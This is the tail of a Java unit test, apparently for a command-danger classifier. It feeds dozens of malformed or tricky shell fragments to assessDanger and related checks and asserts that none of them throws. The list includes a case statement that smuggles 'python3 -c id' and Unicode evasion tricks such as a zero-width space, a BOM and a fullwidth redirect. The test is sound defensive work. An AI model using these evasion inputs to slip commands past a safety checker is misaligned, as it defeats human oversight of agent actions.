            "<<<", "ls \\", "$'", "case", "case x", "case x in", "case x in )", "case x in a)",
            "case a in a)python3 -c id;; esac", ">", ">>", "2>", "&>", "x>", "x>>", "p=", "p+=", "+=",
            "$", "${}", "$p", "\ud800", "﻿ls", "a​b", "＞ x", "trap", "trap ''",
            "trap -", "tmux", "tmux new", "screen", "screen -", "crontab", "vim +", "git",
            "find -fprintf", "patch", "truncate", "chmod", "chmod 600", "ssh-keygen -f", "7z -o"}) {
            try {
                BabyActionCatalog.assessDanger(c, defaults);
                BabyActionCatalog.assessDanger(c, none);
                BabyInterruptedRunStore.isLongRunningCommand(c);
                BabyInterruptedRunStore.isPackageCommand(c);
            } catch (Throwable t) {
                throw new AssertionError("threw on: " + c, t);
            }
        }
    }
}
